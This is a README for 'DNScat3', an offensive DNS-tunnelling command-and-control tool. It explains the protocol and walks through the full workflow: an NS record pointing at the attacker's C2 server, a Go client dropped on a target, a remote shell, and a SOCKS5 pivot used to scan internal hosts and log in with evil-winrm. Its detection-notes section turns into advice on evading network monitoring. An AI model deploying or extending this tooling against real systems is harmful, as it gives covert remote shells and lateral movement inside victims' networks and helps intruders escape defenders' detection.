# DNScat3

> Encrypted DNS C2 tunnel that actually works in 2026.

```
  ██████╗ ███╗   ██╗███████╗ ██████╗ █████╗ ████████╗██████╗ 
  ██╔══██╗████╗  ██║██╔════╝██╔════╝██╔══██╗╚══██╔══╝╚════██╗
  ██║  ██║██╔██╗ ██║███████╗██║     ███████║   ██║    █████╔╝ 
  ██║  ██║██║╚██╗██║╚════██║██║     ██╔══██║   ██║    ╚═══██╗ 
  ██████╔╝██║ ╚████║███████║╚██████╗██║  ██║   ██║   ██████╔╝ 
  ╚═════╝ ╚═╝  ╚═══╝╚══════╝ ╚═════╝╚═╝  ╚═╝  ╚═╝   ╚═════╝  
```

DNS is open everywhere. Every firewall, every hotel WiFi, every corporate network —
they all let DNS through. DNScat3 turns that into a full C2 channel with shell access,
SOCKS5 proxy, channel multiplexing, and real crypto.

dnscat2 is from 2013. It's broken in 2026. Build something that isn't.

**Domain requirement: ≤ 10 characters** (e.g. `121.nl`).
Short domains keep FQDNs at 220 chars — well inside the 253-char DNS limit.

---

## Why not dnscat2?

| | dnscat2 (2013) | **DNScat3** |
|---|---|---|
| Downstream throughput | ~1–3 KB/s | **~500 KB/s** (direct mode) |
| Upstream throughput | ~0.5 KB/s | **~133 KB/s** |
| Response payload | 512 B (no EDNS0) | **3800 B** (EDNS0 4096) |
| Payload per query | ~30 B (3 labels × 10 B) | **104 B** (4 labels × 30 B) |
| Concurrency | stop-and-wait, 1 query | **64 parallel queries** |
| Sliding window | none | **128 chunks in-flight/channel** |
| Encryption | custom, unmaintained | **X25519 + ChaCha20-Poly1305** |
| Key exchange | pre-shared password | **Ephemeral ECDH per session** |
| SOCKS5 proxy | ✗ | ✓ multiplexed channels |
| Multiple channels | ✗ | ✓ |
| Go binary (no deps) | ✗ | ✓ drops on Windows/Linux/ARM |
| Maintained | ✗ last commit ~2019 | ✓ |

---

## Features

- **64 parallel DNS queries** — single asyncio/goroutine UDP socket; all queries
  multiplexed by DNS message ID. Zero blocking.
- **128-entry sliding window per channel** — 128 unACKed chunks in-flight;
  automatic retransmit with exponential back-off.
- **EDNS0 every query** — advertises 4096-byte UDP payload; server returns up to
  **3800 bytes of TXT per response** — 7× more data per round-trip than dnscat2.
- **Ephemeral X25519 ECDH** — fresh keypair every session, HKDF-SHA256 key
  derivation. Zero pre-shared secrets. Forward secrecy.
- **ChaCha20-Poly1305 AEAD** — authenticated encryption. Nonce combines seq,
  channel ID, and padding — prevents nonce reuse across multiplexed channels.
- **zstd/zlib compression** — upstream uses zstd (when installed) or zlib;
  downstream always zlib so the Go binary can decompress. `maybe_decompress`
  auto-detects the frame format.
- **Channel multiplexing** — shell on ch=0, each SOCKS5 TCP connection on ch=1+.
  T_OPEN / T_DATA / T_CLOSE per channel, one session.
- **Shell mode** — PTY shell on Linux/macOS, cmd.exe pipe on Windows.
- **SOCKS5 proxy** — operator connects to server's SOCKS5 port → T_OPEN downstream →
  client makes the TCP connection to internal host → traffic tunnels back.
- **Go single binary** — cross-compiles for 7 targets in one command; drops on
  targets with no Python, no runtime, zero dependencies.
- **Session cleanup** — idle sessions expire after 5 minutes; all tasks and sockets
  cancelled cleanly.

---

## Protocol

### Upstream (client → server, embedded in DNS query subdomains)

```
FQDN format:   <hdr>.<l0>.<l1>.<l2>.<l3>.<domain>

hdr  = 17 hex chars:  T SSSSSSSS QQQQ CCCC
  T        packet type  (1 char, 0x0–0x7)
  SSSSSSSS session ID   (8 chars = 4 bytes random per session)
  QQQQ     sequence     (4 chars, 0–65535 per channel, wraps)
  CCCC     channel ID   (4 chars; 0=shell, 1-N=SOCKS5)

l0–l3   base32(ciphertext), 48 chars each = 30 bytes each
         total: 120 bytes ciphertext = 104 bytes plaintext
         (120 − 16 ChaCha20-Poly1305 authentication tag)

Full FQDN with 6-char domain (121.nl):
  17 + (1+48)×4 + 1 + 6 = 220 chars  <  253 DNS limit ✓
  Domain must be ≤ 10 chars — enforced at startup.
```

### Downstream (server → client, raw binary in DNS TXT records)

```
Binary header (9 bytes):
  byte 0:    ptype
  bytes 1–4: session ID
  bytes 5–6: dn_seq  (uint16 BE, monotonic across all channels per session)
  bytes 7–8: channel_id  (uint16 BE)
  bytes 9+:  ChaCha20-Poly1305 ciphertext (+ 16-byte tag)

With EDNS0 (udp_len=4096): up to 3800 bytes TXT
  → 3800 − 9 (header) − 16 (tag) = 3775 bytes plaintext per response
```

### Packet types

| Type | Value | Dir | Encrypted | Description |
|------|-------|-----|-----------|-------------|
| T_HELLO    | 0x0 | ↑ | No  | Client X25519 pubkey (32 B) |
| T_HELLOR   | 0x1 | ↓ | No  | Server X25519 pubkey (32 B) |
| T_DATA     | 0x2 | ↕ | Yes | Application data chunk |
| T_ACK      | 0x3 | ↕ | No  | Cumulative upstream ACK / downstream poll |
| T_FIN      | 0x4 | ↕ | No  | Close session |
| T_OPEN     | 0x5 | ↕ | Yes | Open SOCKS5 channel (ATYP + addr + port) |
| T_CLOSE    | 0x6 | ↕ | Yes | Close channel (reason byte) |
| T_OPEN_ACK | 0x7 | ↕ | Yes | SOCKS5 connect result (0=ok 1=refused 2=unreach) |

---

## Setup

### 1. NS record — route DNS queries to your server

Point an NS record at your C2 IP. Example for `121.nl`:

```
; DNS zone for 121.nl — add at your registrar:
121.nl.   IN  NS   ns.121.nl.
ns.121.nl. IN  A  <YOUR-C2-IP>
```

Every query for `*.121.nl` now reaches your server directly.

Verify (allow 5–60 min for propagation):

```bash
dig NS 121.nl @8.8.8.8
nslookup -type=NS 121.nl 8.8.8.8
```

### 2. Python dependencies (server + Python client)

```bash
# Recommended — venv + all deps including zstandard:
bash setup-venv.sh
source .venv/bin/activate

# Manual:
pip3 install -r requirements.txt
```

### 3. Go client (drop on target — no Python, no runtime)

```bash
# Build all 7 targets → dist/ in one command:
bash build-agents.sh

# Build single target:
cd go-client && go mod tidy
go build -ldflags="-s -w" -trimpath -o dnscat3 .

# Cross-compile:
GOOS=windows GOARCH=amd64  go build -ldflags="-s -w" -trimpath -o dnscat3.exe .
GOOS=linux   GOARCH=arm64  go build -ldflags="-s -w" -trimpath -o dnscat3-arm64 .
GOOS=darwin  GOARCH=arm64  go build -ldflags="-s -w" -trimpath -o dnscat3-mac-arm64 .
```

---

## Usage

### Server

```bash
# Shell only
sudo python3 server.py --domain 121.nl

# Shell + SOCKS5 proxy
sudo python3 server.py --domain 121.nl \
    --shell-port 4444 --socks-port 5000

# No root (port > 1024)
python3 server.py --domain 121.nl --port 5353

# Debug
sudo python3 server.py --domain 121.nl --debug
```

When a client connects:

```
[12:34:56] INFO  [deadbeef] new session from 10.10.14.3
[12:34:56] INFO  [deadbeef] shell ready    →  nc 127.0.0.1 4444
[12:34:56] INFO  [deadbeef] SOCKS5 ready   →  proxychains 127.0.0.1:5000
```

### Python client (on target)

```bash
# Shell — direct to C2 IP (full EDNS0 3800 B/response):
python3 client.py --domain 121.nl --dns <C2-IP>

# Shell — through recursive resolver (slower, more covert):
python3 client.py --domain 121.nl --dns 8.8.8.8

# SOCKS5 proxy mode:
python3 client.py --domain 121.nl --dns <C2-IP> \
    --mode socks --socks-port 1080
```

### Go client (on target — zero dependencies)

```bash
# Shell
./dnscat3 --domain 121.nl --dns <C2-IP>

# SOCKS5 (local proxy mode — direct TCP from target)
./dnscat3 --domain 121.nl --dns <C2-IP> \
    --mode socks --socks-port 1080
```

### Operator — shell access

```bash
nc 127.0.0.1 4444
```

### Operator — SOCKS5 pivot

```bash
# proxychains4.conf:  socks5 127.0.0.1 5000
proxychains4 curl http://10.0.0.1/
proxychains4 nmap -sT -p 22,80,443,445,3389 10.0.0.0/24
proxychains4 evil-winrm -i 10.0.0.5 -u Administrator -p 'P@ssword1'
```

---

## Architecture

```
Operator              DNScat3 Server                 Target (Client)
    |                       |                                |
    | nc 127.0.0.1:4444     |                                |
    |---------------------->|                                |
    |                       |← T_HELLO (UDP DNS) ────────────|
    |                       |→ T_HELLOR (X25519 pubkey) ─────|
    |                       |      ECDH key derivation       |
    |                       |                                |
    |                       |← 64 parallel T_DATA queries ───|
    |    shell I/O          |  (128-entry sliding window)    |
    |<--------------------->|──────────────────────────────→ |→ /bin/sh
    |                       |                                |
    | proxychains :5000     |                                |
    |──── SOCKS5 CONNECT ──>|                                |
    |                       |→ T_OPEN ch=3 10.0.0.2:80 ─────|
    |                       |← T_OPEN_ACK ch=3 ok ──────────|
    |                       |                                |→ TCP 10.0.0.2:80
    |      HTTP data        |← T_DATA ch=3 (encrypted) ─────|
    |<─────────────────────>|──────────────────────────────→ |
```

---

## Speed tuning

| Flag | Default | Impact |
|------|---------|--------|
| `--dns <C2-IP>` | `8.8.8.8` | **Most impactful** — direct mode bypasses recursive resolvers, full 3800 B/response |
| `--concurrent` | `64` | Parallel DNS workers; reduce to 32 on high-loss links |
| `--window` | `128` | Chunks in-flight per channel; reduce to 64 through recursive resolvers |

**Expected throughput (50 ms RTT):**

| Mode | Upstream | Downstream |
|------|----------|------------|
| Direct (`--dns <C2-IP>`) | ~120–160 KB/s | ~400–600 KB/s |
| Recursive (8.8.8.8) | ~60–90 KB/s | ~100–200 KB/s |

---

## Detection notes

DNS tunnelling is well-detected by modern NDR (Zeek, Darktrace, Vectra).

**Known IOCs for DNScat3:**
- High TXT query rate to a single subdomain tree from one source IP
- Long base32 subdomain labels — 48-char lowercase, 4 per query
- TXT responses with dense binary content, TTL=1
- EDNS0 OPT record in every query (unusual for normal user traffic)
- Every response is unique (no caching behaviour)

**Mitigation options for engagements:**
- Reduce `--concurrent` and `--window` to blend with background DNS traffic
- Point `--dns` at a real recursive resolver (slower but less suspicious)
- Rotate subdomains or domains between sessions
- DoH transport (roadmap) hides queries inside HTTPS

---

## Files

```
DNScat3/
├── proto.py            Protocol constants, encode/decode, zstd/zlib compression
├── crypto.py           X25519 ECDH + HKDF-SHA256 + ChaCha20-Poly1305
├── server.py           Async DNS server — shell/SOCKS5 channels, session management
├── client.py           Async Python client — 64 workers, 128-window, shell + SOCKS5
├── requirements.txt    Python deps: dnslib, cryptography, zstandard (optional)
├── setup-venv.sh       Create .venv and install all deps
├── build-agents.sh     Cross-compile Go client for all 7 platforms → dist/
├── go-client/
│   ├── go.mod          module: golang.org/x/crypto only
│   └── main.go         Go binary — full channel support, shell + SOCKS5, 64 goroutines
└── dist/               Pre-built Go binaries (linux/windows/darwin × amd64/arm64/386)
```

---

## Requirements

**Server / Python client**
- Python 3.11+
- `dnslib >= 0.9.26`
- `cryptography >= 42.0.0`
- `zstandard >= 0.22.0` *(optional — faster upstream compression; falls back to zlib)*

**Go client**
- Go 1.20+ (requires `crypto/ecdh`)
- `golang.org/x/crypto` (auto-fetched by `go mod tidy`)
- CGO disabled — all 7 targets build with `CGO_ENABLED=0`

---

## Roadmap

- [ ] **DoH transport** — DNS-over-HTTPS via Cloudflare/Google; hides queries in HTTPS
- [ ] **DoT transport** — DNS-over-TLS
- [ ] **Timing jitter** — randomised inter-query delays for NDR evasion
- [ ] **Windows ConPTY** in Go client — full interactive PTY on Windows
- [ ] **Domain rotation** — cycle multiple tunnel domains per session
- [ ] **IPv6 AAAA upstream** — encode data in AAAA queries for extra upstream bandwidth

---

## License

[MIT](LICENSE)
